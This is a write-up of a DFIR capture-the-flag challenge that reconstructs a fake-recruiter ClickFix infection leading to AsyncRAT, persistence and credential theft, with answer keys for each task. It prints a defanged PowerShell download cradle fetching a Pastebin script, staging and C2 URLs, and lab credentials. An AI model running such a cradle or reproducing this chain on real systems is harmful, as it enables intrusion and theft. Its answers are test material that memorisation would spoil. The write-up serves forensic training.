# Opportunist

<img src="assets/Opportunist.png" alt="Opportunist Logo" width="250">

| Investigation Details | |
| :--- | :--- |
| **Category** | *DFIR* |
| **Difficulty** | *Medium* |
| **Solve Date** | *10/04/2026* |

---

## Scenario Overview

> Klaus Weber, a DevOps engineer at TechFlow GmbH, reported suspicious activity on his workstation after interacting with what he believed was a legitimate job recruiter. The security team immediately isolated the system and captured a memory dump along with forensic artifacts. Analyze the evidence to determine the scope of compromise and reconstruct the attacker's actions.

*Note: network indicators and the download cradle are defanged (`hxxp` = `http`, `[.]` = `.`). Refang them before using them.*

---

## Task 1
**Klaus became suspicious after speaking with a job recruiter after noticing suspicious activity on his system. When did the attacker first contact him?**

The only chat artifact is the Discord profile folder, an Electron profile with a Chromium HTTP cache (`Cache_Data`) and LevelDB local storage. Since the recruiter and Klaus talked on Discord, I went through the cached API responses and pulled out the `/channels/<id>/messages` responses. They are gzip-compressed JSON, so they have to be decompressed before they can be read.

One of the channels is a DM between Klaus and `xaverorfeo` (display name Xaver_Orfeo), and its earliest message is "Hi Klaus! Xaver from TalentBridge here...", pitching a Senior DevOps Lead role at an unnamed startup. Its timestamp is 2025-11-28T12:29:07 UTC, and Klaus answers 47 seconds later. The LevelDB log has a flush at 13:29 local time that same day, which lines up since the endpoint is on CET (UTC+1).

Side note: the DM channel ID is a Discord snowflake, and decoding it gives 2025-11-24 07:28 UTC, four days before this message. The DM may have had earlier messages that were deleted, but the earliest message that survives is the one above, so that is the answer.

![First message from the recruiter](assets/task1.png)

**Answer:** `2025-11-28 12:29:07`

---

## Task 2
**The phishing site had a legitimate-looking title to blend in and appear trustworthy to the end user. What was the title of the phishing site's URL?**

The recruiter moves Klaus to a "private Discord server" and on 2025-11-29 at 07:14:57 UTC sends `hxxp://discord-invite[.]click/devops`, telling him he has to "verify to join (spam protection)". The domain is a lookalike on a `.click` TLD, served over plain HTTP, while real invites are `discord.gg/...`.

Discord never fetched the link (the message has no embed), so the page title is not in the Discord profile. The page was opened in Chrome, though, and its window title is still in memory. I searched the strings of the PID 3816 dump for `Verification` and one of the hits is `Discord - Verification Required - Google Chrome`, which is the tab title with Chrome's suffix. So the page title is `Discord - Verification Required`, a believable name for a page that asks Klaus to "verify to join".


**Answer:** `Discord - Verification Required`

---

## Task 3
**The victim was tricked into executing a malicious command. What is the decoded command?**

A page that says "verify" and asks the user to paste something is the classic ClickFix pattern, where the victim is told to open the Run dialog and paste a command. So I looked at the Run dialog history in Klaus's NTUSER.DAT with Volatility 3:

`python vol.py -f mem.vmem windows.registry.printkey --key "Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU"`

The output is long because it walks every loaded hive, but the entry under `\??\C:\Users\Klaus Weber\ntuser.dat` has two values. `a` is `gpedit.msc` (older) and `b` is the most recent. It is a `powershell` launch with a hidden window (`-W Hidden`), a policy bypass (`-Exec Bypass`) and an encoded command (`-e`) followed by a long base64 string. The key was last written at 2025-11-29 07:17:38 UTC. The hidden window and the policy bypass are what you'd expect from a lure like this, and `-e` takes base64 of UTF-16LE text, so in CyberChef I used `From Base64` followed by `Decode text (UTF-16LE)`.

It is a download cradle that fetches a script from Pastebin and runs it in memory.

![RunMRU output](assets/task3.1.png)
![CyberChef decode](assets/task3.2.png)

**Answer:** `I[E]X (New-Object Net[.]WebClient)[.]Download[S]tring('hxxps://pastebin[.]com/raw/n6KFbBuZ')`

*Defanged: the brackets in `I[E]X` and `Download[S]tring` are only there so scanners don't treat this file as a script. Remove them, and the ones around the dots, to get the real command.*

---

## Task 4
**The initial payload downloaded a dropper onto the system. What is the full URL from which the dropper was downloaded?**

The Pastebin script from the last task is the stage that pulls down the dropper, so I needed its content. VirusTotal had already scanned the paste URL, and the report's page screenshot shows the whole script. It is only four steps: it sets `%TEMP%\sysupdate.exe` as the target path, downloads `installer.exe` from the staging server into that path, and starts it if the file exists. So the dropper is saved on disk as `sysupdate.exe`, but the URL it came from ends in `installer.exe`.

As a cross-check, the host and the `/payloads/` path match the staging server used by `updater.ps1` in Task 10 (`hxxp://192[.]168[.]1[.]100/payloads/payload.enc`). Side note: `192[.]168[.]1[.]100` is a different host from the C2 server in Task 12 (`172[.]16[.]150[.]130`), so the attacker used separate staging and C2 infrastructure.

The PID 3816 dump also contains an HTTP request line for `GET /payloads/skuld.exe` with `Host: 192[.]168[.]1[.]100`, so more than one payload was hosted on that server. I did not tie that request to a file on disk.

![Dropper URL](assets/task4.png)

**Answer:** `hxxp://192[.]168[.]1[.]100/payloads/installer.exe`

---

## Task 5
**The dropper placed a file on the system. What is the full path of the first file dropped?**

The command ran at 07:17:38, so I looked at what was created right after it in the `$MFT` with MFT Explorer. Four files were created in the same second, 07:17:39, two in `Temp` and two in `Roaming`:

- `\Users\Klaus Weber\AppData\Local\Temp\sysupdate.exe`
- `\Users\Klaus Weber\AppData\Local\Temp\svchost.exe` (3,298,304 bytes)
- `\Users\Klaus Weber\AppData\Roaming\updater.ps1` (975 bytes)
- `\Users\Klaus Weber\AppData\Roaming\winlogon.exe` (43,008 bytes)

Since they share a second, I compared the sub-second part of the `$STANDARD_INFORMATION` creation time: `sysupdate.exe` at 07:17:39.426, `svchost.exe` at .551, `updater.ps1` at .584 and `winlogon.exe` at .980. `sysupdate.exe` is the dropper itself (Task 4), so it has to exist before anything it writes, which makes `svchost.exe` the first file it drops, about 125 ms later. A real `svchost.exe` lives in `System32` and is about 50 KB, so a 3.3 MB copy in a user's Temp folder is a masquerade.

The MFT lists the name in lowercase (`svchost.exe`), but the platform accepted my answer without regard to case.

![Temp folder creation times](assets/task5.1.png)
![Roaming folder creation times](assets/task5.2.png)

**Answer:** `C:\Users\Klaus Weber\AppData\Local\Temp\SvcHost.exe`

---

## Task 6
**A script was created on the endpoint via the initial dropper, which facilitated the staging and execution of another executable masquerading as a legitimate Windows process. When was this malicious file executed?**

The script is `updater.ps1` from the last task, and the masquerading executable is the second `winlogon.exe` in the file list. For execution time I went to the process list with Volatility 3 (`windows.pstree`, `windows.psscan` and `windows.cmdline`).

The real `winlogon.exe` is PID 580 from `System32`, started at boot (06:49:12). There is a second one, PID 3816, running from `C:\Users\Klaus Weber\AppData\Roaming\winlogon.exe`, created at 2025-11-29 07:17:40. It is a 32-bit (Wow64) process in session 1, and its parent PID 6564 is not in either list because it had already exited. That fits the hidden PowerShell that ran the chain and then ended. 07:17:40 is two seconds after the RunMRU write and about one second after the files were created, so the timeline is consistent.

![Process list](assets/task6.png)

**Answer:** `2025-11-29 07:17:40`

---

## Task 7
**What was the total number of bytes exfiltrated over the network by the first dropped malicious file?**

Windows does not record per-process traffic in a simple log, but SRUM does. I parsed `SRUDB.dat` with SrumECmd, using the `SOFTWARE` hive for the ID map, and looked at the Network Usage output. SRUM identifies each application by its path, so I searched for the Temp `svchost.exe`:

`\device\harddiskvolume3\users\klaus weber\appdata\local\temp\svchost.exe`

It has a single record, with `BytesSent` of 297,708 and `BytesReceived` of 42,801. I took the sent value, since the question asks about data leaving the machine. SRUM writes in batches, so the timestamp on that row (07:49:00 UTC) is when it was flushed, not when the packets were sent.

Side note: SRUM also shows `Temp\sysupdate.exe`, the dropper from Task 4, which received about 788 KB and sent about 9 KB.

![SRUM network usage](assets/task7.png)

**Answer:** `297708`

---

## Task 8
**The attacker established multiple persistence mechanisms on the system to maintain access. What is value name of the first persistence mechanism established?**

I started with the user's Run key in NTUSER.DAT. The `Run` key has a value named `Realtek HD Audio Universal Service` pointing to a file I will come back to in the next task, so I entered that, and it was rejected. The reason is that it was not the first mechanism, so I went to the `SOFTWARE` hive and looked for scheduled tasks.

The hive was dirty, so Registry Explorer needed the `.LOG1` and `.LOG2` files in the same folder to replay the transaction logs. Under `Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree` there is a root-level task called `SystemUpdate`, the only non-Microsoft task written in the attack window. Its key was last written at 2025-11-29 07:17:39.680 UTC, which is 96 ms after `updater.ps1` was created and about 10 seconds before the Run key.

In `TaskCache\Tasks`, the entry for its GUID has `Author` set to `DESKTOP-ABQN1U5\Klaus Weber`, a `Date` of `2025-11-29T08:17:39` (local time), and an `Actions` value that decodes to:

`powershell.exe` run with `-NoP -NonI`, a hidden window (`-W Hidden`), a policy bypass (`-ExecutionPolicy Bypass`), and `-File` pointing at `C:\Users\Klaus Weber\AppData\Roaming\updater.ps1`

So the task is what keeps `updater.ps1` running, and it repeats every few minutes (`sysdata.tmp`, the payload file it creates in Task 11, was last written at 09:42:01, and `updater.ps1` was last accessed in the same second, as the Task 5 screenshots show).

![TaskCache Tree](assets/task8.1.png)
![Task actions](assets/task8.2.png)

**Answer:** `SystemUpdate`

---

## Task 9
**What is the value name of the second persistence mechanism that was established?**

This is the Run key value from the last task. In Klaus's NTUSER.DAT (transaction logs replayed first), `Software\Microsoft\Windows\CurrentVersion\Run` has a value named `Realtek HD Audio Universal Service` whose data is `C:\Users\Klaus Weber\AppData\Roaming\Microsoft\Protect\SecurityHealthSystray.exe`. The key was last written at 07:17:50.640 UTC, and the file was created at 07:17:50.641 on disk, so one script did both.

Two things make it stand out. The name imitates a Realtek audio service while the file imitates a Windows Security process. And the file sits in `Roaming\Microsoft\Protect`, the folder Windows uses for DPAPI master keys, which is a spot nobody looks at. Its size (3,298,304 bytes) is also identical to the Temp `svchost.exe`, so it is probably a copy of the same binary. The other three Run values are legitimate (Edge, OneDrive and Discord).

![Run key](assets/task9.png)

**Answer:** `Realtek HD Audio Universal Service`

---

## Task 10
**What is the SHA256 hash of the script the attacker used to decrypt the C2 payload?**

The only script the attacker left is `updater.ps1`, and it is also what the `SystemUpdate` task runs. It was not available as a file, but `windows.filescan` listed its file object at `0xc50fa720dd60`, so I dumped it from memory:

`python vol.py -f mem.vmem -o dump_out windows.dumpfiles --virtaddr 0xc50fa720dd60`

The dumped `DataSectionObject` is 4,096 bytes because cache pages are padded with zeros. The real file is 975 bytes (from the MFT record), so I kept only the first 975 bytes, confirmed the length, and took the SHA-256 of that.

The script downloads `payload.enc`, decodes it with XOR, writes the result as `winlogon.exe` in `AppData` and starts it hidden, which makes it the decryption script from the question.

![filescan entry for updater.ps1](assets/task10.1.png)
![dumpfiles output](assets/task10.2.png)

**Answer:** `2d4124a46a7a6a9e9b1bf2d100b5ff98a63ee6e05b21dc1138a637788cf992a0`

---

## Task 11
**What xor key did the attacker use to decrypt the C2 malware payload?**

Reading the same script, the logic is a short sequence of steps. I'm describing them here instead of pasting the code, since it is a working dropper:

| Step | What the script does |
| :--- | :--- |
| 1 | Downloads `payload.enc` from the staging server (Task 4) into `%TEMP%\sysdata.tmp` |
| 2 | Reads the file's bytes and XORs each one with a single-byte key |
| 3 | Writes the result to `%APPDATA%\winlogon.exe` |
| 4 | Starts that file with a hidden window |
| 5 | Deletes `sysdata.tmp` |

The decoding is a single `-bxor` operation applied to every byte, with the key `0x42`. This also explains an artifact from earlier: `sysdata.tmp` has exactly the same size as the dropped `winlogon.exe` (43,008 bytes), which is expected from a byte-for-byte XOR.


**Answer:** `0x42`

---

## Task 12
**What is the attackers C2 IP and port?**

I checked the network connections with `windows.netscan` and filtered for PID 3816. It has one established connection from the victim (`172[.]16[.]150[.]129:50029`) to `172[.]16[.]150[.]130:6606`, created at about 07:17:43, three seconds after the process started. It is also the only connection to that host in the scan. The address is private, on the same /24 as the victim.

I double checked it in the process dump, where `172[.]16[.]150[.]130` and `6606` sit next to each other in the managed heap, right before a `GetHostAddresses` call.

![netscan](assets/task12.png)

**Answer:** `172[.]16[.]150[.]130:6606`

---

## Task 13
**The C2 payload used an external URL to fetch its config. What is the full URL?**

I dumped the process memory of PID 3816 with `windows.memmap --pid 3816 --dump`. It starts with an `MZ` header for a 32-bit .NET executable. .NET stores string literals as UTF-16, so I searched the dump for Pastebin URLs in that encoding. The stager URL from Task 3 does not appear in this process at all, and the only Pastebin URL is `hxxps://pastebin[.]com/raw/C2pMswe8`.

The binary's `Settings` class confirms it. `Ports` and `Hosts` are both `null`, and the `Pastebin` field holds this URL, so the client downloads the real host and port from the paste at runtime. That matches the IP and port that sit together in the heap in the last task.

VirusTotal had also scanned the config paste, and its report shows the content is just `172[.]16[.]150[.]130:6606`, the same address as the established connection.

![VirusTotal report for the config paste](assets/task13.png)

**Answer:** `hxxps://pastebin[.]com/raw/c2pMswe8`

---

## Task 14
**The payload was identified as a possible remote access trojan belonging to a well-known malware family. What is the malware version and the key value?**

The same `Settings` class gives the answer. The class names in the dump (`Client.Algorithm.Aes256`, `Client.Settings`, `MessagePackLib`, and a leftover `Stub.exe` assembly name) are the layout of AsyncRAT, and the settings are stored in plain text:

| Setting | Value |
| :--- | :--- |
| Version | `0.5.7B` |
| Key | `NYAN CAT` |
| MTX (mutex) | `9Y76TvDOYnbMRwKz` |
| Pastebin | `hxxps://pastebin[.]com/raw/C2pMswe8` |
| InstallFile / InstallFolder | `winlogon.exe` / `AppData` |
| Install / Anti / BDOS | `false` / `false` / `false` |
| Delay / Group | `3` / `Debug` |

`Install` is `false`, so the RAT does not install itself, which is why the persistence in Tasks 8 and 9 comes from the script. `Anti` is also `false`, which fits it running without issue inside a VMware guest. As a side check, SRUM's app ID for the RAT contains `winlogon.exe!2025/11/28:09:44:06`, the same compile time as the PE header, so the dump matches the file on disk.


**Answer:** `0.5.7B_NYAN CAT`

---

## Task 15
**The attacker stole the victim's Docker Hub credentials alongside other critical information. What are the stolen credentials?**

This one is in the process dump of PID 3816 from the earlier tasks, so I searched its strings for `docker`. The most useful hit is a plaintext document in the dump titled `TechFlow Internal Credentials - CONFIDENTIAL`. It has five entries (VPN access, GitHub organization admin, AWS root account, Jenkins CI/CD and Docker Hub), and the Docker Hub entry is:

```text
Docker Hub:
Username: techflow-devops
Password: D0ck3rHub_2025!
```

The question says the credentials were stolen "alongside other critical information", and the four other entries in the same document fit that wording. As a double check, the dump also holds Edge's saved-login data for `hxxps://login[.]docker[.]com/u/login/password` with the username `techflow-devops`. That password is stored as an encrypted `v10` blob, so it only confirms the username and the plaintext password comes from the document.

One caveat: the dump is a full memory map and also holds data from other places (parts of the `$MFT` and the Discord profile, for example), so the strings alone don't prove which component read the document. I'm taking it as the stolen set because of how the question is phrased.


**Answer:** `techflow-devops:D0ck3rHub_2025!`

---

## Summary

| Area | Finding |
| :--- | :--- |
| Initial access | Fake recruiter "Xaver from TalentBridge" (`xaverorfeo`) contacts Klaus on Discord at 2025-11-28 12:29:07 UTC and sends the invite link `hxxp://discord-invite[.]click/devops` on 2025-11-29 at 07:14:57 UTC |
| Execution | ClickFix-style lure: Klaus pastes a hidden, encoded PowerShell command into the Run dialog at 07:17:38 UTC, a cradle that runs a script from `pastebin[.]com/raw/n6KFbBuZ` |
| Dropper | The Pastebin script downloads `hxxp://192[.]168[.]1[.]100/payloads/installer.exe` into `%TEMP%\sysupdate.exe` and runs it; the first file that dropper writes is `C:\Users\Klaus Weber\AppData\Local\Temp\svchost.exe` (3,298,304 bytes, 07:17:39.551 UTC, 297,708 bytes sent per SRUM) |
| Staging | `updater.ps1` (975 bytes) downloads `payload.enc` from `192[.]168[.]1[.]100` to `%TEMP%\sysdata.tmp`, XORs it with `0x42`, writes `%APPDATA%\winlogon.exe` and runs it hidden; SHA-256 `2d4124a46a7a6a9e9b1bf2d100b5ff98a63ee6e05b21dc1138a637788cf992a0` |
| Masquerading | Fake `winlogon.exe` (PID 3816, executed 07:17:40 UTC, parent exited) and a 3.3 MB `SecurityHealthSystray.exe` in the DPAPI `Protect` folder |
| Persistence | 1) Scheduled task `SystemUpdate` (07:17:39.680 UTC) running `updater.ps1`; 2) Run key value `Realtek HD Audio Universal Service` (07:17:50.640 UTC) pointing to `SecurityHealthSystray.exe` |
| Payload | AsyncRAT 0.5.7B, key `NYAN CAT`, mutex `9Y76TvDOYnbMRwKz`, group `Debug`, 43,008 bytes |
| Infrastructure | Staging `192[.]168[.]1[.]100`; C2 `172[.]16[.]150[.]130:6606` (established 07:17:43 UTC), resolved at runtime from `pastebin[.]com/raw/C2pMswe8` |
| Credential theft | A plaintext `TechFlow Internal Credentials - CONFIDENTIAL` document (VPN, GitHub org admin, AWS root, Jenkins, Docker Hub) is present in the RAT's process dump; Docker Hub login `techflow-devops:D0ck3rHub_2025!`, with a matching saved `login[.]docker[.]com` login in Edge |
| MITRE ATT&CK mapping | T1566.003 (Phishing: Spearphishing via Service), T1204.004 (User Execution: Malicious Copy and Paste), T1059.001 (PowerShell), T1105 (Ingress Tool Transfer), T1027 (Obfuscated Files or Information), T1140 (Deobfuscate/Decode Files or Information), T1036.005 (Masquerading: Match Legitimate Name or Location), T1053.005 (Scheduled Task), T1547.001 (Registry Run Keys / Startup Folder), T1102.001 (Web Service: Dead Drop Resolver), T1552.001 (Unsecured Credentials: Credentials In Files) |